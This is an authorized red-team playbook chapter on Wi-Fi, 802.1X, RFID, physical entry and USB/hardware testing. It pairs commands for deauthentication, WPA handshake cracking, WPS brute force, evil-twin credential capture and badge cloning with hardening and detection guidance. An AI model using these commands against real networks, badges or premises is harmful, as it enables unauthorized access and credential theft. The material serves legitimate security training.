---
title: "Wireless, Physical & Hardware Red Teaming"
description: "Authorized physical and wireless red-team playbook: RF and Wi-Fi fundamentals, WPA/WPA2/WPA3, aircrack-ng/hcxtools/hashcat, WPS, 802.1X enterprise attacks, rogue AP/evil twin, Bluetooth/RFID, physical entry and badge cloning, USB/HID and hardware implants, detection, hardening, labs, and references."
chapter: 16
phase: "Physical & Wireless"
difficulty: "intermediate"
order: 16
tags: ["wireless", "wifi", "wpa2", "wpa3", "rfid", "physical", "usb", "hardware", "bluetooth", "sdr"]
---

## Operational Objective

Physical and wireless red teaming tests whether **facility access controls, badge systems, network access control, Wi-Fi security, and endpoint device policies** resist an attacker with proximity. These tests carry **elevated legal, safety, and privacy risk**: always obtain explicit written authorization for exact sites, times, people, frequencies, and techniques.

**Non-negotiable safety/legal rules:**

- **No RF jamming** or interference with public safety, aviation, medical, emergency, cellular, or licensed spectrum; comply with local radio regulations (FCC/Ofcom/ARCEP/etc.) and equipment power limits.
- **No warrantless interception** of communications; wiretap/privacy laws vary. Capture only authorized networks/traffic and minimize bystander data.
- **Physical entry only** at authorized locations, dates, and times; carry authorization letter/emergency contacts; do not damage property, bypass safety/fire systems, or enter restricted areas beyond scope; avoid confrontations and stop if challenged unless the RoE defines a cover story/notification process.
- **Do not clone/use real payment cards, IDs, or access badges** outside approved test targets; protect cardholder/credential data; return/destroy test badges/implants and document all clones.
- **Hardware/USB implants** only on in-scope devices; avoid malware, data destruction, or leaving unauthorized devices unattended in production beyond the planned test.

---

## 1. RF & Wi-Fi Fundamentals

### IEEE 802.11 Essentials

| Concept | Meaning / Test Relevance |
|---|---|
| **Bands/channels** | 2.4 GHz (1–14, overlapping channels), 5 GHz (UNII bands), 6 GHz (Wi-Fi 6E/7); channel width (20/40/80/160 MHz) affects capture and interference |
| **SSID / BSSID** | Network name vs AP radio MAC; hidden SSIDs still appear in probe/association frames |
| **Frames** | Management (beacon, probe, auth, assoc, deauth/disassoc), control (ACK, RTS/CTS, block ack), data (encrypted payload) |
| **Open vs WEP/WPA/WPA2/WPA3** | Open = no link encryption; WEP broken; WPA/WPA2-Personal use PSK/4-way handshake; WPA2/WPA3-Enterprise use 802.1X/EAP |
| **WPA2-Personal** | PSK + 4-way handshake (PMK derived from passphrase+SSID; PTK/GTK session keys); attacker captures handshake/PMKID and cracks passphrase offline |
| **WPA3-Personal** | SAE (Dragonfly) replaces PSK handshake, resists offline dictionary attacks; PMF mandatory; transition mode may allow downgrade to WPA2 |
| **PMF (802.11w)** | Protected Management Frames protect deauth/disassoc; reduces spoofed deauth disruption/evil-twin coercion |
| **802.1X/EAP** | Enterprise auth: PEAP-MSCHAPv2, EAP-TLS, EAP-TTLS, LEAP (legacy) etc.; client certificate validation and server cert trust are critical |
| **WPS** | PIN/PBC setup; PIN brute force/weak implementations have been attacked; disable WPS |
| **WIDS/WIPS** | Wireless IDS/IPS detects rogue APs, evil twins, deauth floods, spoofed BSSIDs |
| **Client isolation / guest network** | Prevents client-to-client traffic; guest VLAN segmentation limits lateral movement |
| **RF monitoring** | Spectrum analyzers/SDR identify interference, rogue transmitters, device types, and unauthorized RF |

### Physical Layer & Other Radios

- **Bluetooth/BLE:** pairing, legacy PIN, Just Works, GATT enumeration, BLE advertising; test only approved devices/locations. Tools: `bluetoothctl`, `btmon`, `hcitool`, `bettercap` BLE modules, `gatttool`/`bleak`.
- **RFID/NFC:** 125 kHz low-frequency (HID Prox, EM4100) vs 13.56 MHz high-frequency (MIFARE Classic/DESFire, NFC); UHF RFID; access-control readers; cloning/mifare attacks require authorized badges/readers.
- **Sub-GHz/other RF:** garage/gate remotes, key fobs, sensors, industrial controls; rolling codes vs fixed codes; SDR capture/replay only on owned/authorized devices and frequencies.
- **Cellular/LoRa/Zigbee/Z-Wave:** generally out of scope unless explicitly authorized; check spectrum laws and avoid interfering with production/neighbor systems.

---

## 2. Wi-Fi Reconnaissance & Capture (Authorized Lab)

Set up an adapter supporting monitor mode and frame injection (check chipset/driver; `iw list` shows supported modes). Use an isolated lab AP with your own devices first.

```bash
# Interface discovery and monitor mode (examples; interfaces vary)
iw dev
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
sudo iw dev wlan0 set channel 6
# Or with aircrack-ng suite
sudo airmon-ng check kill
sudo airmon-ng start wlan0
iw dev

# Scan nearby networks (passive/active) and capture handshakes
sudo airodump-ng wlan0mon
sudo airodump-ng --band abg wlan0mon
sudo airodump-ng --bssid <AP_BSSID> -c <CHANNEL> -w labcap wlan0mon
# Bettercap/Kismet alternatives
sudo kismet -c wlan0mon
sudo bettercap -iface wlan0mon
```

**Deauthentication-assisted capture (authorized lab only):** deauth frames can force a client to reconnect so you can capture a WPA handshake; they are disruptive and prevented by PMF. Never deauth production/neighbor networks.

```bash
# Send a small number of deauth frames to your own lab client only (disruptive; authorized lab)
sudo aireplay-ng --deauth 3 -a <AP_BSSID> -c <CLIENT_MAC> wlan0mon
# Verify captured handshake
sudo airodump-ng --bssid <AP_BSSID> -c <CHANNEL> -w labcap wlan0mon
# Crack WPA/WPA2-Personal capture
sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt -b <AP_BSSID> labcap-01.cap
```

**Modern capture (hcxtools):** `hcxdumptool` can capture PMKID/association frames from clients/APs; convert with `hcxpcapngtool` to hashcat 22000 format. Support varies by driver/AP/client; EAPOL/PMKID capture requires activity.

```bash
sudo hcxdumptool -i wlan0mon -o lab.pcapng --enable_status=1
hcxpcapngtool -o lab.22000 lab.pcapng
hashcat -m 22000 lab.22000 /usr/share/wordlists/rockyou.txt
# Show cracked result
hashcat -m 22000 lab.22000 --show
```

**WPS testing (authorized lab):**

```bash
sudo wash -i wlan0mon
sudo reaver -i wlan0mon -b <AP_BSSID> -vv -S
sudo bully -i wlan0mon -b <AP_BSSID> -v
```

**WPA3:** SAE handshakes are not cracked like WPA2 PSK; test **transition-mode downgrade**, weak enterprise configuration, PMF enforcement, management-frame protections, and client behavior. Do not assume WPA3 is immune to implementation flaws—patch clients/APs and verify version/certification. Current tools for SAE/transition testing vary; validate on your own lab AP/device with current documentation.

**Cracking caveats:** WPA2-Personal passphrase strength is the primary defense; long random passphrases make offline cracking infeasible. Captured handshakes prove a handshake was captured, not that the network is inherently broken; report weak passphrase/PSK sharing, legacy WPA/WEP, WPS enabled, missing PMF/WPA3, rogue AP exposure, and segmentation issues accurately.

---

## 3. Enterprise Wi-Fi (802.1X/EAP) & Rogue AP Testing

### Enterprise Attack Surfaces

- **Server certificate validation:** if clients do not validate the RADIUS server certificate/CA/name, an attacker can run a rogue AP/RADIUS that captures EAP credentials/challenge-response (evil twin). **Fix:** configure clients to validate server cert, pin CA/name, use EAP-TLS with client certs where possible.
- **Legacy EAP:** LEAP/MSCHAPv2 without server cert validation are susceptible to credential capture/offline cracking; EAP-TTLS/PEAP inner methods matter.
- **RADIUS secrets:** shared secrets, weak configs, exposed RADIUS servers; protect with allow-listing, TLS/IPsec, MFA/identity integration.
- **SSID/roaming:** corporate SSID configured on user devices (including BYOD) may auto-connect to evil twin; use managed profiles, certificate validation, disable auto-join to open/untested networks.
- **Guest/IoT segmentation:** guest/IoT VLAN with weak/blank PSK or MAC auth can be a pivot; enforce isolation and NAC.

```bash
# Evil-twin/EAP credential capture in an isolated authorized lab (EAPHammer/hostapd-mana)
sudo eaphammer -i wlan0 --channel 6 --auth wpa-eap --essid "LabCorp" --creds --negotiate balanced
# Hostapd-mana / FreeRADIUS-WPE are alternatives; capture logs show EAP identity/MSCHAPv2 challenge-response.
# Crack captured challenge-response with appropriate hashcat mode (verify example hashes) or asleap for LEAP.
```

**Rogue AP test:** deploy a lab AP/SSID mimicking an approved network (or same SSID with different BSSID) using `hostapd`/`hostapd-mana`/`airbase-ng`; observe whether clients associate, WIDS alerts, NAC detects, and whether access is isolated. Do not impersonate client SSIDs outside scope; never capture real credentials without explicit approval.

```apache
# Minimal hostapd open rogue AP lab example (/etc/hostapd/hostapd.conf)
interface=wlan1
driver=nl80211
ssid=LabGuest
hw_mode=g
channel=6
```

```bash
sudo hostapd /etc/hostapd/hostapd.conf
# Bettercap AP/proxy modules for authorized lab exercises (check current syntax)
sudo bettercap -iface wlan1
# > wifi.ap on
# > net.probe on
```

**Bluetooth/RFID hardware commands:**

```bash
# Bluetooth discovery (authorized devices only)
bluetoothctl
# inside: power on; scan on; devices; info <MAC>
sudo btmon
# Proxmark3 CLI examples (device connected via USB; verify antenna/region)
proxmark3 /dev/ttyACM0
# pm3 > hf search
# pm3 > lf hid read
# pm3 > hf 14a reader
```

**SDR/RF tools (legal lab/owned devices only):** RTL-SDR/HackRF/Airspy with `rtl_sdr`, `gqrx`, `inspectrum`, `Universal Radio Hacker`, `gnuradio`. Capture/replay of fixed-code remotes on owned devices illustrates weak replay protection; rolling-code systems should reject replays. Never transmit on bands/frequencies you are not licensed/authorized to use; no jamming or interference.

---

## 4. RFID, Badge Systems & Physical Access Testing

### Access-Control Concepts

- **125 kHz proximity cards** (HID Prox, EM4100) often use static IDs; cloning is common with specialized hardware. **13.56 MHz** (MIFARE Classic/DESFire, NFC) may use keys/secure elements; Classic Crypto1 is broken, DESFire is stronger when properly configured. **Smart cards/PIV/CAC** with cryptographic challenge-response are much harder to clone.
- **Card readers** may support Wiegand, OSDP (secure channel if configured), biometrics, PIN + badge (something you have + know). Wiegand is unencrypted/weak over reader-to-controller wiring; OSDP with Secure Channel is recommended.
- **Physical controls:** locks, turnstiles, mantraps, electric strikes, door contacts, guards, reception/visitor logs, CCTV, alarms, fire/emergency exits (never block or compromise life-safety systems).

### Testing Techniques (Authorized Only)

- **Reconnaissance:** observe entrance/exit flow, badge readers, delivery/loading docks, smoking areas, visitor procedures, employee attire/badges visible online, job postings for badge vendors, dumpster/trash procedures (only if in scope; avoid trespass).
- **Tailgating/piggybacking:** walk behind an employee with a plausible pretext; observe whether doors/alarms enforce one-person entry. Do not force doors, damage locks, or bypass emergency exits in ways that endanger people or violate fire code.
- **Pretexting/impersonation:** delivery person, IT support, vendor, auditor, new employee; use approved scripts and identification/authorization letter; know when to abort and notify contact.
- **Lock bypass/lockpicking:** authorized physical team may use picks, tension tools, shims, under-door tools, bumping/rekeying assessment; practice on your own locks and comply with local laws. Do not drill/damage locks unless explicitly approved; report lock vulnerabilities (e.g., exposed latch, crash bars, shimmed padlocks) rather than causing damage.
- **Badge cloning:** only for approved test cards/readers; record card type/frequency/ID, clone to test medium, verify access against test door/reader, restrict/return/destroy clones, and log access times. Never clone personal payment/ID cards or leave cloned badges unattended.
- **Reader/controller assessment:** check if Wiegand or unencrypted OSDP wiring is exposed; brute-force/default credentials in access-control software only if in scope; verify anti-passback/tailgating alarms, lock re-lock, alarm response, and visitor management.

**Tools:** Proxmark3, Flipper Zero (with appropriate modules and legal compliance), MIFARE/libnfc tools (`mfoc`, `mfcuk`, `nfc-list`, `libnfc`), Wiegand analyzers, lock pick sets, under-door tool, shims, door wedges (for propping authorized test doors only), body cameras/radios (per policy), clipboard/uniform/props for pretexts. Document any tools carried and remove after scope.

**Physical report evidence:** photos of doors/readers/exterior (avoid photographing people/security screens/PII unless approved), timestamps, path walked, doors accessed, badge IDs/token types, guard responses, alarm times, and recommendations. Redact badge secrets/access codes from wide distribution.

---

## 5. USB, HID, Network Implants & Hardware

### USB / HID Attacks

- **Malicious USB devices** can present as HID keyboards (Rubber Ducky/BadUSB), network adapters, storage, or composite devices; HID keystroke injection can type commands quickly into an unlocked session.
- **USB drop tests** evaluate whether users plug in unknown media and whether endpoint policies block/alert; require explicit approval and endpoint controls; never use real malware.
- **Detection/control:** disable/block unapproved USB classes via GPO/Intune (USB device control), Device Guard/Windows Defender Device Control, endpoint DLP, BIOS locks, port blocking/epoxy, OS autorun disabled for removable media, HID anomaly/beacon detection, EDR USB/process telemetry, user awareness. Test with benign text output only.

**Benign HID lab test (Rubber Ducky DuckyScript):**

```text
DELAY 1500
GUI r
DELAY 500
STRING notepad
ENTER
DELAY 1000
STRING Authorized USB HID test
ENTER
```

```bash
# Linux USB/hardware visibility
lsusb -t
sudo dmesg -w | grep -i usb
# USBGuard example: list devices/policies (do not lock yourself out on remote systems!)
usbguard list-devices
usbguard generate-policy > rules.conf  # review carefully before applying
```

### Network Implants & Drop Boxes

- **Purpose-built devices** (e.g., tiny Linux computers, LAN turtles, network taps, hardware keyloggers) can provide out-of-band access/persistence when physically placed. Only deploy on in-scope, approved ports/locations; consider power/heat/network, VLAN/NAC, MAC authentication, and cleanup. Document device ID/serial, network port, power source, and retrieval.
- **Hardware keyloggers** inline with keyboards can capture credentials; use only on approved test systems; modern USB HID encryption/inline protection and tamper seals/port locks help. Never place on shared production/executive systems without explicit approval and safe handling.
- **Supply chain/hardware** risks: counterfeit/refurbished devices, firmware backdoors, unsupported firmware, exposed debug/console ports; verify hardware provenance, secure boot/TPM, firmware updates, and asset inventory.
- **Defense:** port security/802.1X/NAC, disabling unused ports, MACsec where feasible, cable locks/tamper-evident seals, locked racks/cabinets, CCTV/badge logs, hardware inventory, EDR USB telemetry, device control, firmware/BIOS passwords and secure boot, and periodic physical walkthroughs.

---

## 6. Physical & Wireless Detection, Hardening & Safety

### Wireless Hardening

- **WPA3/SAE + PMF mandatory** where clients support; avoid WPA/WEP/TKIP; use long unique passphrases or enterprise 802.1X with certificate validation; disable WPS and push-button setup; isolate guest/IoT networks; disable unused SSIDs/radios.
- **802.1X hardening:** validate RADIUS server certificate/name on clients; use EAP-TLS with client certs where possible; avoid PEAP-MSCHAPv2 without server cert validation; protect RADIUS with IPsec/TLS, MFA/identity integration, and monitoring.
- **WIDS/WIPS:** detect rogue APs, evil twins, deauth/flood, BSSID spoofing, ad-hoc/soft APs, unauthorized SSIDs; locate transmitters; alert SOC.
- **Physical:** visitor escorts/badges, anti-tailgating/mantrap/turnstile policies, badge photo/identity checks, anti-passback, lock/key management, camera/alarm monitoring, secure delivery areas, no sensitive documents in dumpsters/shred policy, security awareness for tailgating/phone calls, device control/USB counseling, and periodic physical penetration tests.
- **Incident response:** preserve logs (WIDS, badge/access logs, CCTV, NAC, EDR, DHCP), locate/remove rogue devices, disable cloned badges, rotate affected PSKs/credentials, and integrate physical alarms with SOC.

### Detection Signals

| Domain | Signals |
|---|---|
| Wi-Fi | WIDS rogue AP/evil twin/deauth, unexpected BSSIDs/SSIDs, PMKID/handshake capture attempts, association failures/floods, new AP near facility, excessive probe requests |
| 802.1X/RADIUS | Auth failures/success anomalies, unknown NAS/AP, certificate errors, EAP methods/identity anomalies, repeated auth retries |
| Physical | Badge access outside hours/anomalies, tailgating door alarms, forced/held doors, visitor badge misuse, missing/duplicate badge IDs, CCTV review |
| USB/hardware | New HID/network device, USB mass storage/HID events, unauthorized MAC/NAC port, unexpected DHCP client/device, BIOS/firmware changes, EDR alerts on HID input/process chains |
| RF | Unauthorized transmissions in facility, anomalous sub-GHz/Bluetooth/RFID activity, tampered devices/antennas |

---

## 7. Wireless, Physical & Hardware Lab Exercises

1. Build a lab AP with WPA2-PSK and WPA3-SAE/transition modes; capture/convert WPA2 handshake/PMKID with `hcxdumptool`/`hcxpcapngtool`; crack a weak lab passphrase with `hashcat -m 22000`; demonstrate that a strong random PSK resists.
2. Configure 802.1X (FreeRADIUS/hostapd) with PEAP-MSCHAPv2; test an evil-twin lab AP with/without client CA validation; document the difference and remediation.
3. Test WPS on your own lab AP (PIN lockout behavior); disable WPS and verify.
4. On owned test badges/readers, read a 125 kHz badge with Proxmark3, clone to a test card, document, then destroy/return and verify access logs.
5. Perform a safe USB drop/HID lab test on an isolated machine; compare with USB device control/EDR enabled; clean up.
6. Run a tabletop physical intrusion scenario (tailgating/delivery pretext) with facility/security team; measure guard/alert response and write recommendations.

---

## References

- IEEE 802.11 — [Standard overview / Wi-Fi Alliance security](https://www.wi-fi.org/security)
- Wi-Fi Alliance — [WPA3 Specification / Security](https://www.wi-fi.org/discover-wi-fi/security)
- RFC 4017 / IEEE 802.1X — [EAP methods / 802.1X overview](https://standards.ieee.org/ieee/802.1X/7345/)
- NIST SP 800-153 — [Guidelines for Securing Wireless Local Area Networks (WLANs)](https://csrc.nist.gov/pubs/sp/800/153/final)
- NIST SP 800-97 — [Establishing Wireless Robust Security Networks](https://csrc.nist.gov/pubs/sp/800/97/final)
- `aircrack-ng` — [Official GitHub Repository & Documentation](https://github.com/aircrack-ng/aircrack-ng)
- `hcxtools` / `hcxdumptool` — [ZerBea repositories](https://github.com/ZerBea/hcxdumptool) and [hcxtools](https://github.com/ZerBea/hcxtools)
- Hashcat — [WPA/WPA2 mode 22000 example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- `eaphammer` — [s0lst1c3/eaphammer](https://github.com/s0lst1c3/eaphammer)
- `hostapd-mana` — [sensepost/hostapd-mana](https://github.com/sensepost/hostapd-mana)
- Proxmark3 — [RfidResearchGroup/proxmark3](https://github.com/RfidResearchGroup/proxmark3) & [Documentation](https://github.com/RfidResearchGroup/proxmark3/wiki)
- `bettercap` — [Official Documentation](https://www.bettercap.org/)
- `kismet` — [Official Documentation](https://www.kismetwireless.net/)
- eCFR — [47 CFR Part 15: Radio Frequency Devices](https://www.ecfr.gov/current/title-47/chapter-I/subchapter-A/part-15) (verify local spectrum/equipment rules)
- CISA — [USB Device Control / Hardware Security guidance](https://www.cisa.gov/resources-tools/resources)
- Microsoft Learn — [Kernel DMA Protection for Thunderbolt](https://learn.microsoft.com/en-us/windows/security/hardware-security/kernel-dma-protection-for-thunderbolt) and [Device Control Report / USB protection](https://learn.microsoft.com/en-us/defender-endpoint/device-control-report)
- MITRE ATT&CK — [T1200: Hardware Additions](https://attack.mitre.org/techniques/T1200/), [T1557: Adversary-in-the-Middle](https://attack.mitre.org/techniques/T1557/), [T1091: Replication Through Removable Media](https://attack.mitre.org/techniques/T1091/), [T1189: Drive-by Compromise](https://attack.mitre.org/techniques/T1189/)
- ISO/IEC 27001 — [Information Security Management System standard](https://www.iso.org/standard/27001.html)
